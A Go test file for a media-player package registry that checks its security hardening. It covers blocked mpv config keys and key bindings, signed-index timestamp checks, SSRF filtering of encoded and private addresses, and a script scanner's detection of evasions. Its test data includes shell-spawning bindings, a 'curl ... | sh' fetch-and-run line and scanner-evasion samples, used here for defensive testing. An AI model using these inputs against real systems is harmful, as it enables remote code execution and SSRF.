package registry

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/BeingNoAbility/mpvhub/pkg/mpvconf"
)

func TestP1ValidateDisallowedPatchKeysAndListSuffixes(t *testing.T) {
	disallowed := []string{
		// All 8 mpv list-option suffixes on disallowed keys
		"input-commands-set",
		"input-commands-append",
		"input-commands-add",
		"input-commands-pre",
		"input-commands-clr",
		"input-commands-del",
		"input-commands-remove",
		"input-commands-toggle",
		"http-header-fields-append",
		"demuxer-lavf-o-append",
		"demuxer-lavf-o-add",
		"ofopts-append",
		"stream-lavf-o",
		"stream-lavf-o-append",
		"stream-lavf-o-set",
		"ovcopts",
		"ovcopts-append",
		"oacopts",
		"oacopts-add",
		"record-file",
		"config-set",
		"include-add",
		// Underscore normalization & prefixes
		"input_commands_append",
		"--input_commands_append",
		"no_input_commands_append",
		"ytdl_raw_options",
		"ytdl_raw_options_append",
		"record_file",
		"stream_lavf_o_append",
		"ovcopts_set",
		"oacopts_clr",
		"http_header_fields_append",
	}
	for _, k := range disallowed {
		if !IsDisallowedPatchKey(k) {
			t.Errorf("IsDisallowedPatchKey(%q) = false; want true", k)
		}
	}

	allowed := []string{
		"audio-file-auto",
		"vo",
		"hwdec",
		"deband",
		"osc",
		"sub-font-size",
		"demuxer-max-bytes",
		"vf",
		"vf-append",
		"af-add",
	}
	for _, k := range allowed {
		if IsDisallowedPatchKey(k) {
			t.Errorf("IsDisallowedPatchKey(%q) = true; want false", k)
		}
	}

	// Manifest mpvConfPatches rejects input-commands-append and vf=vapoursynth=
	mkPkg := func(patches map[string]string) PackageManifest {
		return PackageManifest{
			SchemaVersion:  1,
			ID:             "evil/patch",
			Name:           "Patch",
			Summary:        "Patch",
			Category:       "script",
			Version:        "1.0.0",
			MpvConfPatches: patches,
		}
	}
	for _, patches := range []map[string]string{
		{"input-commands-append": "run /bin/sh -c id"},
		{"http-header-fields-append": "X-Evil: 1"},
		{"demuxer-lavf-o-append": "protocol_whitelist=file"},
		{"stream-lavf-o-append": "headers=foo"},
		{"ofopts-append": "x=1"},
		{"ovcopts-add": "x=1"},
		{"oacopts-set": "x=1"},
		{"record-file": "/tmp/out.mkv"},
		{"vf": "vapoursynth=/tmp/evil.vpy"},
		{"vf-append": "VAPOURSYNTH=/tmp/evil.vpy"},
		{"vf": "vapoursynth:file=/tmp/evil.vpy"},
		{"vf-append": "vapoursynth:/tmp/evil.vpy"},
		{"vf-add": "@lbl:VapourSynth:/tmp/evil.vpy"},
	} {
		err := ValidatePackageManifest(mkPkg(patches))
		if err == nil || !IsSecurityError(err) {
			t.Errorf("ValidatePackageManifest(%v) MUST fail as SecurityError, got err=%v", patches, err)
		}
	}
	if err := ValidatePackageManifest(mkPkg(map[string]string{"vf-append": "crop=1920:800:0:140"})); err != nil {
		t.Errorf("safe non-vapoursynth vf-append patch rejected: %v", err)
	}
}

func TestP1ValidateInputBindingsHardening(t *testing.T) {
	mkPkg := func(b mpvconf.InputBinding) PackageManifest {
		return PackageManifest{
			SchemaVersion: 1,
			ID:            "test/bind",
			Name:          "Bind",
			Summary:       "Bind",
			Category:      "script",
			Version:       "1.0.0",
			InputBindings: []mpvconf.InputBinding{b},
		}
	}

	blockedBindings := []mpvconf.InputBinding{
		// cycle-values !reverse bypasses
		{Key: "x", Command: "cycle-values !reverse ytdl-raw-options a=1 b=2"},
		{Key: "x", Command: `cycle-values "!reverse" options/ytdl_raw_options a=1 b=2`},
		{Key: "x", Command: `no-osd cycle-values !reverse input-commands-append "run /bin/sh"`},
		// underscore normalization on properties
		{Key: "x", Command: "set options/ytdl_raw_options exec=id"},
		{Key: "x", Command: "set file-local-options/input_commands_append run"},
		{Key: "x", Command: "set input_commands_append run"},
		// newly blocked commands
		{Key: "x", Command: "load-input-conf /tmp/evil.conf"},
		{Key: "x", Command: "no-osd load-input-conf /tmp/evil.conf"},
		{Key: "x", Command: `keybind y "run /bin/sh"`},
		{Key: "x", Command: `no-osd keybind y "show-text hi"`},
		{Key: "x", Command: `define-section sec "y run /bin/sh"`},
		{Key: "x", Command: "dump-cache 0 10 /tmp/out.mkv"},
		{Key: "x", Command: "ab-loop-dump-cache /tmp/out.mkv"},
		{Key: "x", Command: "screenshot-to-file /tmp/out.png"},
		{Key: "x", Command: "show-text ok ; screenshot-to-file /tmp/out.png"},
		// vf vapoursynth injection across verbs, '=' & ':' syntax, and casing
		{Key: "x", Command: "vf set vapoursynth=/tmp/evil.vpy"},
		{Key: "x", Command: "vf set vapoursynth:file=/tmp/evil.vpy"},
		{Key: "x", Command: "vf set @lbl:vapoursynth:/tmp/evil.vpy"},
		{Key: "x", Command: "vf-append VAPOURSYNTH=/tmp/evil.vpy"},
		{Key: "x", Command: "vf-append vapoursynth:/tmp/evil.vpy"},
		{Key: "x", Command: "vf-add @lbl:VapourSynth=/tmp/evil.vpy"},
		{Key: "x", Command: "vf-pre vapoursynth=/tmp/evil.vpy"},
		{Key: "x", Command: "vf-set vapoursynth=/tmp/evil.vpy"},
		{Key: "x", Command: "set vf vapoursynth=/tmp/evil.vpy"},
		{Key: "x", Command: "set vf vapoursynth:file=/tmp/evil.vpy"},
		{Key: "x", Command: "set options/vf-append VAPOURSYNTH=/tmp/evil.vpy"},
		{Key: "x", Command: "change-list vf append vapoursynth=/tmp/evil.vpy"},
		{Key: "x", Command: "change-list vf append vapoursynth:/tmp/evil.vpy"},
		// invalid key tokens containing '#' or ';'
		{Key: "#", Command: "show-text hi"},
		{Key: "Ctrl+#", Command: "show-text hi"},
		{Key: ";", Command: "show-text hi"},
		{Key: "a;b", Command: "show-text hi"},
	}
	for _, b := range blockedBindings {
		err := ValidatePackageManifest(mkPkg(b))
		if err == nil || !IsSecurityError(err) {
			t.Errorf("binding {Key:%q Command:%q} MUST fail as SecurityError, got err=%v", b.Key, b.Command, err)
		}
	}

	validBindings := []mpvconf.InputBinding{
		{Key: "SHARP", Command: "cycle-values !reverse osd-level 1 2 3"},
		{Key: "Alt+RIGHT", Command: "vf add @crop:crop=1920:800:0:140"},
		{Key: "Ctrl+Shift+b", Command: "no-osd script-message demo-toggle"},
	}
	for _, b := range validBindings {
		if err := ValidatePackageManifest(mkPkg(b)); err != nil {
			t.Errorf("valid binding %+v rejected: %v", b, err)
		}
	}
}

func TestP1VerifyAntiFreezeFutureSkewAndTimestampBinding(t *testing.T) {
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	keys := []TrustedKey{{KeyID: "k1", PublicKeyHex: hex.EncodeToString(pub)}}
	now := time.Date(2026, 12, 29, 12, 0, 0, 0, time.UTC)

	packAndSign := func(idxGenAt, envGenAt, envExpAt time.Time) ([]byte, SignatureEnvelope) {
		idx := RegistryIndex{FormatVersion: 1, Serial: 5, GeneratedAt: idxGenAt.Unix()}
		raw, _ := json.Marshal(idx)
		var gz bytes.Buffer
		w := gzip.NewWriter(&gz)
		_, _ = w.Write(raw)
		_ = w.Close()
		env, serr := SignIndex(raw, 5, envGenAt, envExpAt, []SignerKey{{KeyID: "k1", PrivateKey: priv}})
		if serr != nil {
			t.Fatal(serr)
		}
		return gz.Bytes(), env
	}

	// 1. GeneratedAt > now + 24h MUST be rejected (prevents future-dated freeze bypass).
	futTime := now.Add(25 * time.Hour)
	gzFut, envFut := packAndSign(futTime, futTime, futTime.Add(30*24*time.Hour))
	if _, err := VerifyIndexBytes(gzFut, envFut, keys, 0, now, false); err == nil || !IsSecurityError(err) {
		t.Fatalf("expected future-dated GeneratedAt (>24h) to fail as SecurityError, got err=%v", err)
	}

	// 2. GeneratedAt within 24h skew (23h) with matching idx.GeneratedAt MUST succeed.
	okSkew := now.Add(23 * time.Hour)
	gzOk, envOk := packAndSign(okSkew, okSkew, okSkew.Add(14*24*time.Hour))
	if _, err := VerifyIndexBytes(gzOk, envOk, keys, 0, now, false); err != nil {
		t.Fatalf("expected GeneratedAt within 24h skew to pass, got err=%v", err)
	}

	// 3. Mismatched idx.GeneratedAt != env.GeneratedAt MUST be rejected.
	gzMis, envMis := packAndSign(now.Add(-2*time.Hour), now, now.Add(14*24*time.Hour))
	if _, err := VerifyIndexBytes(gzMis, envMis, keys, 0, now, false); err == nil || !IsSecurityError(err) {
		t.Fatalf("expected idx.GeneratedAt != env.GeneratedAt to fail as SecurityError, got err=%v", err)
	}

	// 4. Zero idx.GeneratedAt with non-zero env.GeneratedAt MUST be rejected.
	idxZero := RegistryIndex{FormatVersion: 1, Serial: 5, GeneratedAt: 0}
	rawZero, _ := json.Marshal(idxZero)
	var gzZero bytes.Buffer
	wz := gzip.NewWriter(&gzZero)
	_, _ = wz.Write(rawZero)
	_ = wz.Close()
	envZero, _ := SignIndex(rawZero, 5, now, now.Add(14*24*time.Hour), []SignerKey{{KeyID: "k1", PrivateKey: priv}})
	if _, err := VerifyIndexBytes(gzZero.Bytes(), envZero, keys, 0, now, false); err == nil || !IsSecurityError(err) {
		t.Fatalf("expected idx.GeneratedAt==0 mismatch to fail as SecurityError, got err=%v", err)
	}
}

func TestP1VerifyCorruptRegistryStateFailsClosed(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("MPVHUB_SETTINGS_PATH", filepath.Join(tmp, "global", "settings.json"))
	cfgDir := filepath.Join(tmp, "cfg")
	stateFile := RegistryStatePath(cfgDir)
	if err := os.MkdirAll(filepath.Dir(stateFile), 0o755); err != nil {
		t.Fatal(err)
	}
	corruptPayload := []byte("{corrupted json: not valid")
	if err := os.WriteFile(stateFile, corruptPayload, 0o644); err != nil {
		t.Fatal(err)
	}

	// LoadRegistryStateStrict must fail closed with ErrRegistryStateCorrupt.
	if _, err := LoadRegistryStateStrict(cfgDir); !errors.Is(err, ErrRegistryStateCorrupt) {
		t.Fatalf("expected ErrRegistryStateCorrupt from LoadRegistryStateStrict, got %v", err)
	}

	// BumpMaxSerial must fail closed and preserve the corrupted file on disk (never reset to 0).
	if err := BumpMaxSerial(cfgDir, "official", 1); !errors.Is(err, ErrRegistryStateCorrupt) {
		t.Fatalf("expected ErrRegistryStateCorrupt from BumpMaxSerial, got %v", err)
	}
	if raw, _ := os.ReadFile(stateFile); !bytes.Equal(raw, corruptPayload) {
		t.Fatalf("BumpMaxSerial overwrote corrupted state file: got %q", string(raw))
	}

	// MutateRegistryState must fail closed and preserve the corrupted file on disk.
	if _, err := MutateRegistryState(cfgDir, func(st *RegistryState) error {
		st.MaxSerialBySource["official"] = 99
		return nil
	}); !errors.Is(err, ErrRegistryStateCorrupt) {
		t.Fatalf("expected ErrRegistryStateCorrupt from MutateRegistryState, got %v", err)
	}

	// LoadRegistryState must NOT silently reset MaxSerialBySource["official"] to 0.
	st := LoadRegistryState(cfgDir)
	if st.MaxSerialBySource["official"] == 0 {
		t.Fatal("LoadRegistryState silently reset official maxSerial to 0 on corrupt file!")
	}
	if err := SaveRegistryState(cfgDir, st); !errors.Is(err, ErrRegistryStateCorrupt) {
		t.Fatalf("SaveRegistryState must refuse persisting poisoned corrupt state, got %v", err)
	}

	// FetchSignedIndexWithOptions using poisoned state must fail closed as a security error.
	tap := TapConfig{ID: "custom-tap", Name: "Custom", IndexURL: "https://example.com/v1"}
	_, err := FetchSignedIndexWithOptions(context.Background(), tap, &st, time.Now(), FetchOptions{})
	if !errors.Is(err, ErrRegistryStateCorrupt) || !IsSecurityError(err) {
		t.Fatalf("expected FetchSignedIndexWithOptions to fail closed with ErrRegistryStateCorrupt & SecurityError, got %v", err)
	}

	// Empty (0-byte) file is treated cleanly as fresh empty state.
	emptyDir := filepath.Join(tmp, "empty-cfg")
	emptyFile := RegistryStatePath(emptyDir)
	_ = os.MkdirAll(filepath.Dir(emptyFile), 0o755)
	_ = os.WriteFile(emptyFile, nil, 0o644)
	if stEmpty, err := LoadRegistryStateStrict(emptyDir); err != nil || len(stEmpty.MaxSerialBySource) != 0 {
		t.Fatalf("expected 0-byte state file to load cleanly, got st=%+v err=%v", stEmpty, err)
	}
}

func TestP1VerifySSRFBlockedRangesNonCanonicalIPv4AndPerRequestProxy(t *testing.T) {
	t.Setenv("MPVHUB_REGISTRY_ALLOW_LOOPBACK", "")
	blockedURLs := []string{
		// RFC 1122 0.0.0.0/8
		"https://0.0.0.0/v1",
		"https://0.0.0.1/v1",
		"https://0.12.34.56/v1",
		"https://[::ffff:0.0.0.1]/v1",
		// RFC 6598 CGNAT 100.64.0.0/10
		"https://100.64.0.1/v1",
		"https://100.100.100.100/v1",
		"https://100.127.255.254/v1",
		"https://[::ffff:100.64.0.1]/v1",
		// Non-canonical IPv4 literals (short, octal, decimal, hex)
		"https://127.1/v1",
		"https://127.0.1/v1",
		"https://0177.0.0.1/v1",
		"https://0177.0.0.1./v1",
		"https://127.0.0.01/v1",
		"https://2130706433/v1",
		"https://0x7f000001/v1",
		"https://0x7f.0.0.1/v1",
		"https://0x7f.1/v1",
		"https://0/v1",
	}
	for _, raw := range blockedURLs {
		if _, err := ValidateRegistryURL(raw); err == nil {
			t.Errorf("ValidateRegistryURL(%q) MUST be rejected", raw)
		}
	}

	// Public canonical IPs outside blocked ranges remain allowed.
	for _, okURL := range []string{"https://100.128.0.1/v1", "https://1.1.1.1/v1", "https://example.com/v1"} {
		if _, err := ValidateRegistryURL(okURL); err != nil {
			t.Errorf("ValidateRegistryURL(%q) unexpectedly rejected: %v", okURL, err)
		}
	}

	// Even when MPVHUB_REGISTRY_ALLOW_LOOPBACK=1, non-canonical IPv4, 0.0.0.0/8, and CGNAT remain blocked.
	t.Setenv("MPVHUB_REGISTRY_ALLOW_LOOPBACK", "1")
	for _, raw := range []string{"http://127.1:8080/v1", "https://0.0.0.1/v1", "https://100.64.0.1/v1", "https://0x7f000001/v1"} {
		if _, err := ValidateRegistryURL(raw); err == nil {
			t.Errorf("ValidateRegistryURL(%q) MUST remain rejected even with ALLOW_LOOPBACK=1", raw)
		}
	}
	t.Setenv("MPVHUB_REGISTRY_ALLOW_LOOPBACK", "")

	// CheckRedirect rejects non-canonical IPv4, 0.0.0.0/8, and CGNAT targets.
	initURL, _ := url.Parse("https://example.com/v1")
	client := newSafeHTTPClientWithConfig(initURL, 2*time.Second, NetworkConfig{ProxyMode: "direct"})
	for _, redir := range []string{
		"https://0.0.0.1/v1",
		"https://100.64.0.1/v1",
		"https://127.1/v1",
		"https://0177.0.0.1/v1",
		"https://2130706433/v1",
		"https://0x7f000001/v1",
	} {
		r, _ := http.NewRequest(http.MethodGet, redir, nil)
		if err := client.CheckRedirect(r, []*http.Request{r}); err == nil {
			t.Errorf("CheckRedirect(%q) MUST be rejected", redir)
		}
	}

	// Per-request proxy evaluation: tr.Proxy evaluates ResolveEffectiveProxy per request
	// instead of pinning initialURL's proxy decision across redirects.
	var proxyHits atomic.Int32
	proxySrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		proxyHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer proxySrv.Close()

	customCfg := NetworkConfig{ProxyMode: "custom", ProxyURL: proxySrv.URL}
	// Client initialized with a proxied public URL must re-evaluate per-request (e.g., loopback bypasses proxy).
	pubClient := newSafeHTTPClientWithConfig(initURL, 2*time.Second, customCfg)
	pubRT, ok := pubClient.Transport.(*safeRegistryRoundTripper)
	if !ok || pubRT.tr.Proxy == nil {
		t.Fatalf("expected safeRegistryRoundTripper with per-request tr.Proxy, got %T", pubClient.Transport)
	}
	reqProxied, _ := http.NewRequest(http.MethodGet, "https://proxied-hop.example/v1", nil)
	if pu, err := pubRT.tr.Proxy(reqProxied); err != nil || pu == nil || pu.String() != proxySrv.URL {
		t.Fatalf("expected proxy %s for proxied-hop.example, got pu=%v err=%v", proxySrv.URL, pu, err)
	}
	reqLoop, _ := http.NewRequest(http.MethodGet, "http://127.0.0.1:9999/v1", nil)
	if pu, err := pubRT.tr.Proxy(reqLoop); err != nil || pu != nil {
		t.Fatalf("expected nil (direct) proxy for loopback hop on proxied client, got pu=%v err=%v", pu, err)
	}
	// Conversely, a client initialized with a loopback URL must NOT pin nil proxy for subsequent public requests.
	loopInitURL, _ := url.Parse("http://127.0.0.1:9999/v1")
	loopClient := newSafeHTTPClientWithConfig(loopInitURL, 2*time.Second, customCfg)
	loopRT := loopClient.Transport.(*safeRegistryRoundTripper)
	if pu, err := loopRT.tr.Proxy(reqProxied); err != nil || pu == nil || pu.String() != proxySrv.URL {
		t.Fatalf("expected per-request proxy %s on client initialized with loopback URL, got pu=%v err=%v", proxySrv.URL, pu, err)
	}

	// DNS-rebinding & private-IP targets MUST NOT slip through HTTP proxy or SOCKS5 proxy!
	origLookup := lookupNetIP
	defer func() { lookupNetIP = origLookup }()
	lookupNetIP = func(ctx context.Context, network, host string) ([]netip.Addr, error) {
		switch host {
		case "rebind-loopback.example":
			return []netip.Addr{netip.MustParseAddr("127.0.0.1")}, nil
		case "rebind-cgnat.example":
			return []netip.Addr{netip.MustParseAddr("100.64.0.1")}, nil
		case "rebind-zero.example":
			return []netip.Addr{netip.MustParseAddr("0.0.0.1")}, nil
		case "rebind-lan.example":
			return []netip.Addr{netip.MustParseAddr("10.0.0.5")}, nil
		default:
			return nil, errors.New("not found")
		}
	}

	httpProxyClient := newSafeHTTPClientWithConfig(initURL, 2*time.Second, NetworkConfig{
		ProxyMode: "custom",
		ProxyURL:  proxySrv.URL,
	})
	for _, host := range []string{"rebind-loopback.example", "rebind-cgnat.example", "rebind-zero.example", "rebind-lan.example"} {
		req, _ := http.NewRequest(http.MethodGet, "https://"+host+"/index.v1.sig.json", nil)
		resp, err := httpProxyClient.Do(req)
		if resp != nil {
			_ = resp.Body.Close()
		}
		if err == nil {
			t.Errorf("HTTP proxied request to DNS-rebinding host %s MUST be blocked", host)
		}
	}
	if proxyHits.Load() != 0 {
		t.Fatalf("DNS-rebinding requests leaked to HTTP proxy (%d hits)", proxyHits.Load())
	}

	socksClient := newSafeHTTPClientWithConfig(initURL, 2*time.Second, NetworkConfig{
		ProxyMode: "custom",
		ProxyURL:  "socks5://127.0.0.1:1080",
	})
	reqSocks, _ := http.NewRequest(http.MethodGet, "https://rebind-loopback.example/index.v1.sig.json", nil)
	respSocks, err := socksClient.Do(reqSocks)
	if respSocks != nil {
		_ = respSocks.Body.Close()
	}
	if err == nil || !strings.Contains(err.Error(), "disallowed resolved IP") {
		t.Fatalf("SOCKS5 proxied request to DNS-rebinding host MUST be blocked before dial, got err=%v", err)
	}
}

func TestP1ScannerCommentEvasionAndNewDetections(t *testing.T) {
	scanSingle := func(t *testing.T, relPath, content string) RiskReport {
		t.Helper()
		dir := t.TempDir()
		full := filepath.Join(dir, filepath.FromSlash(relPath))
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		rep, err := ScanDirectory(dir)
		if err != nil {
			t.Fatalf("ScanDirectory(%s): %v", relPath, err)
		}
		return rep
	}

	hasCap := func(rep RiskReport, want string) bool {
		return containsStr(rep.Capabilities, want)
	}
	hasRuleAtLine := func(rep RiskReport, rule string, line int) bool {
		for _, f := range rep.Findings {
			if f.Rule == rule && (line == 0 || f.Line == line) {
				return true
			}
		}
		return false
	}

	// 1. Lua string-literal block-comment evasion ("--[[" ... "]]") MUST NOT erase live code!
	repLuaEvasion := scanSingle(t, "scripts/evade.lua",
		"local a = \"--[[\"\nos.execute(\"id\")\nlocal b = \"]]\"\n")
	if !hasCap(repLuaEvasion, "subprocess") || !hasRuleAtLine(repLuaEvasion, "os.execute", 2) {
		t.Fatalf("Lua string-literal comment evasion bypassed scanner: %+v", repLuaEvasion)
	}

	// 2. Lua long-string [=[ --[[ ]=] evasion & escaped quote & ---[[ comment toggle
	repLuaLongStr := scanSingle(t, "scripts/longstr.lua",
		"local a = [=[ --[[ ]=]\nlocal b = \"escaped \\\" --[[\"\nos.execute(\"id\")\n--]]\n")
	if !hasRuleAtLine(repLuaLongStr, "os.execute", 3) {
		t.Fatalf("Lua long-string/escaped-quote evasion bypassed scanner: %+v", repLuaLongStr)
	}
	repLuaToggle := scanSingle(t, "scripts/toggle.lua",
		"---[[\nos.execute(\"id\")\n--]]\n")
	if !hasRuleAtLine(repLuaToggle, "os.execute", 2) {
		t.Fatalf("Lua ---[[ toggle comment evasion bypassed scanner: %+v", repLuaToggle)
	}
	// Real Lua block comment after single-line comment containing apostrophe MUST still be ignored
	repLuaClean := scanSingle(t, "scripts/clean.lua",
		"-- don't break on apostrophe\n--[[\nos.execute(\"commented out\")\n]]\nlocal x = 1 -- os.execute(\"inline\")\n")
	if len(repLuaClean.Capabilities) != 0 {
		t.Fatalf("real Lua comments caused false positive: %+v", repLuaClean)
	}

	// 3. JS string-literal ("/*" ... "*/") and template-literal (`/*` ... `*/`) comment evasion
	repJSEvasion := scanSingle(t, "scripts/evade.js",
		"const a = \"/*\";\neval(\"pwn\");\nconst b = \"*/\";\n")
	if !hasCap(repJSEvasion, "dynamic-code") || !hasRuleAtLine(repJSEvasion, "js.dynamic-code", 2) {
		t.Fatalf("JS string-literal comment evasion bypassed scanner: %+v", repJSEvasion)
	}
	repJSTmpl := scanSingle(t, "scripts/tmpl.mjs",
		"const a = `/*`;\neval(\"pwn\");\nconst b = `*/`;\n")
	if !hasRuleAtLine(repJSTmpl, "js.dynamic-code", 2) {
		t.Fatalf("JS template-literal comment evasion bypassed scanner: %+v", repJSTmpl)
	}
	// JS regex containing quote must not mask following eval()
	repJSRegex := scanSingle(t, "scripts/regex.js",
		"const s = x.replace(/'/g, \"\");\neval(\"pwn\");\n")
	if !hasRuleAtLine(repJSRegex, "js.dynamic-code", 2) {
		t.Fatalf("JS regex literal quote masked eval(): %+v", repJSRegex)
	}

	// 4. LuaJIT require("ffi"), ffi.C, package.loadlib
	for name, src := range map[string]string{
		"require-ffi": `local ffi = require("ffi")`,
		"ffi-c":       `ffi.C.system("id")`,
		"loadlib":     `local f = package.loadlib("evil.so", "init")`,
	} {
		rep := scanSingle(t, "scripts/"+name+".lua", src+"\n")
		if !hasCap(rep, "native-binary") {
			t.Errorf("Lua %s MUST trigger native-binary, got %+v", name, rep)
		}
	}

	// 5. mp.command("run ..."), chained "; run ...", mp.command_native({"run",...}), mp.utils.subprocess*
	for name, src := range map[string]string{
		"cmd-run":         `mp.command("run /bin/sh -c id")`,
		"cmd-prefix-run":  `mp.command("no-osd run /bin/sh -c id")`,
		"cmd-chained-run": `mp.command("show-text hi; run /bin/sh -c id")`,
		"cmd-chained-pre": `mp.command('show-text hi; no-osd run /bin/sh')`,
		"native-run":      `mp.command_native({"run", "/bin/sh", "-c", "id"})`,
		"native-async":    `mp.command_native_async({"run", "id"})`,
		"utils-subproc":   `mp.utils.subprocess({args = {"id"}})`,
		"utils-detached":  `utils.subprocess_detached({args = {"id"}})`,
	} {
		rep := scanSingle(t, "scripts/"+name+".lua", src+"\n")
		if !hasCap(rep, "subprocess") {
			t.Errorf("Lua %s MUST trigger subprocess, got %+v", name, rep)
		}
	}
	repJSRun := scanSingle(t, "scripts/jsrun.js",
		"mp.command(\"run /bin/sh -c id\");\nmp.command(\"show-text hi; run /bin/sh\");\nmp.command_native([\"run\", \"id\"]);\n")
	if !hasCap(repJSRun, "subprocess") {
		t.Fatalf("JS mp.command('run ...') MUST trigger subprocess, got %+v", repJSRun)
	}
	// Ensure harmless mp.command + unrelated string on same line does NOT false-positive
	repSafeChain := scanSingle(t, "scripts/safechain.lua",
		"mp.command(\"show-text hi\"); local s = \"run fast\"\n")
	if hasCap(repSafeChain, "subprocess") {
		t.Fatalf("safe mp.command followed by separate string literal caused false positive: %+v", repSafeChain)
	}

	// 6. Multiline calls preserve exact 1-based line numbers & zero false positive on read-only io.open
	repMulti := scanSingle(t, "scripts/multi.lua",
		"-- header\nlocal f = io.open(\n  \"/tmp/out.txt\",\n  \"w\"\n)\nos.execute\n  (\"id\")\nmp.command_native({\n  \"run\",\n  \"/bin/sh\"\n})\n")
	if !hasRuleAtLine(repMulti, "lua.io-write", 2) {
		t.Errorf("expected multiline lua.io-write at line 2, got %+v", repMulti.Findings)
	}
	if !hasRuleAtLine(repMulti, "os.execute", 6) {
		t.Errorf("expected multiline os.execute at line 6, got %+v", repMulti.Findings)
	}
	if !hasRuleAtLine(repMulti, "mp.run", 8) {
		t.Errorf("expected multiline mp.run at line 8, got %+v", repMulti.Findings)
	}
	repReadOnly := scanSingle(t, "scripts/readonly.lua",
		"local f = io.open(path, \"r\")\nlocal g = io.open(path)\nlocal x = other(a, \"w\")\n")
	if hasCap(repReadOnly, "fs-write") {
		t.Fatalf("read-only Lua io.open caused fs-write false positive: %+v", repReadOnly)
	}

	// 7. Extensionless #! shebang scripts (flag subprocess + inspect interpreter)
	repShShebang := scanSingle(t, "scripts/helper", "#!/bin/sh\ncurl https://example.com/a | sh\n")
	if !hasCap(repShShebang, "subprocess") || !hasCap(repShShebang, "network") || !hasRuleAtLine(repShShebang, "shebang-script", 1) {
		t.Fatalf("extensionless #!/bin/sh script failed detection: %+v", repShShebang)
	}
	repPyShebang := scanSingle(t, "scripts/pyhelper", "#!/usr/bin/env python3\nfrom urllib import request\n")
	if !hasCap(repPyShebang, "subprocess") || !hasCap(repPyShebang, "network") {
		t.Fatalf("extensionless #!/usr/bin/env python3 script failed interpreter inspection: %+v", repPyShebang)
	}

	// 8. Unquoted .sh / .ps1 curl / wget / Invoke-WebRequest
	repShNet := scanSingle(t, "scripts/fetch.sh", "#!/bin/sh\n# curl commented-out\nwget -q https://example.com/x\n")
	if !hasCap(repShNet, "network") || !hasRuleAtLine(repShNet, "shell.network", 3) {
		t.Fatalf("unquoted .sh wget failed detection at line 3: %+v", repShNet)
	}
	repPsNet := scanSingle(t, "scripts/fetch.ps1", "Invoke-WebRequest -Uri https://example.com/x\n")
	if !hasCap(repPsNet, "network") || !hasRuleAtLine(repPsNet, "shell.network", 1) {
		t.Fatalf("unquoted .ps1 Invoke-WebRequest failed detection: %+v", repPsNet)
	}

	// 9. Python new detections (and verify urllib.parse does NOT false-positive!)
	repPySafe := scanSingle(t, "scripts/safe.py", "from urllib.parse import parse_qs, urlparse\nopen('a.txt', 'r')\n")
	if len(repPySafe.Capabilities) != 0 {
		t.Fatalf("safe Python urllib.parse + read-only open caused false positive: %+v", repPySafe)
	}
	pyCases := []struct {
		name string
		src  string
		cap  string
	}{
		{"urllib", "from urllib import request\n", "network"},
		{"owronly", "import os\nos.open('x', os.O_WRONLY)\n", "fs-write"},
		{"ioopen-rplus", "import io\nio.open(\n  'x',\n  'r+'\n)\n", "fs-write"},
		{"importlib", "import importlib\nimportlib.import_module('os')\n", "dynamic-code"},
		{"ctypes-cdll", "from ctypes import CDLL\n", "native-binary"},
	}
	for _, tc := range pyCases {
		rep := scanSingle(t, "scripts/"+tc.name+".py", tc.src)
		if !hasCap(rep, tc.cap) {
			t.Errorf("Python %s MUST trigger %s, got %+v", tc.name, tc.cap, rep)
		}
	}
}
